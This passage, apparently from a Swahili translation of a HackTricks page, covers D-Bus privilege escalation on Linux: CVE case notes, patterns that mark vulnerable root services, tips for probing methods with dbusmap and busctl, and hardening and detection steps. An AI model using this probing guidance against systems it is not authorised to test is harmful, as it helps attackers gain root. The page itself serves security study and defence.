| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Huduma iliyokuwa ikiendeshwa kama root ilifichua kiolesura cha D-Bus ambacho watumiaji wasio na mapendeleo wangeweza kusanidi upya, ikijumuisha kupakia tabia ya makro iliyodhibitiwa na mshambuliaji. | Ikiwa daemon inafichua **usimamizi wa kifaa/wasifu/mipangilio** kwenye basi la mfumo, chukulia usanidi unaoweza kuandikwa na vipengele vya makro kama njia za kutekeleza msimbo, si tu "mipangilio". |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Proksi ya uoanifu iliyokuwa ikiendeshwa kama root ilipeleka maombi kwa huduma za nyuma bila kuhifadhi muktadha wa usalama wa mpigaji simu wa awali, hivyo huduma za nyuma ziliamini kuwa proksi hiyo ilikuwa UID 0. | Chukulia huduma za D-Bus za **proksi / daraja / uoanifu** kama aina tofauti ya hitilafu: ikiwa zinapeleka simu zenye mapendeleo, hakikisha jinsi UID ya mpigaji simu/muktadha wa Polkit unavyofika kwenye huduma ya nyuma. |

Mifumo ya kuzingatia:
1. Huduma inaendeshwa **kama root kwenye basi la mfumo**.
2. Aidha hakuna **ukaguzi wa uidhinishaji**, au ukaguzi unafanywa kwa **mtu anayelengwa asiye sahihi**.
3. Mbinu inayoweza kufikiwa hatimaye hubadilisha hali ya mfumo: kusakinisha vifurushi, kubadilisha watumiaji/makundi, kusanidi kipakiaji cha kuwasha, kusasisha wasifu wa kifaa, kuandika faili, au kutekeleza amri moja kwa moja.

Tumia `dbusmap --enable-probes` au `busctl call` kwa mkono ili kuthibitisha kama mbinu inaweza kufikiwa, kisha kagua XML ya sera ya huduma na vitendo vya Polkit ili kubaini ni **mtu gani** hasa anayeidhinishwa.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Uimarishaji na Ugunduzi: Hatua za Haraka zenye Manufaa

* Tafuta sera zinazoweza kuandikwa na kila mtu au zilizo wazi kwa *kutuma/kupokea*:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Hitaji Polkit kwa mbinu hatari – hata proksi za *root* zinapaswa kupitisha PID ya *mpigaji simu* kwa `polkit_authority_check_authorization_sync()` badala ya PID zao wenyewe.
* Ondoa mapendeleo kwa visaidizi vinavyoendeshwa kwa muda mrefu (tumia `sd_pid_get_owner_uid()` kubadilisha nafasi za majina baada ya kuunganisha kwenye basi).
* Ikiwa huwezi kuondoa huduma, angalau *iweke wigo* kwenye kundi maalum la Unix na uzuie ufikiaji katika sera yake ya XML.
* Timu ya ulinzi: nasa basi la mfumo ukitumia `busctl capture > /var/log/dbus_$(date +%F).pcapng` kisha uliingize kwenye Wireshark ili kugundua hitilafu zisizo za kawaida.

---

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kuongezeka kwa Mapendeleo kupitia USBCreator D-Bus kwenye Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: Huduma ya D-Bus inaruhusu mtumiaji yeyote asiye na mapendeleo kufanya usanidi](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Kukwepa Uthibitishaji katika Huduma ya Proksi ya Deepin D-Bus (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - "Nmap ya D-Bus"](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - Hati za D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
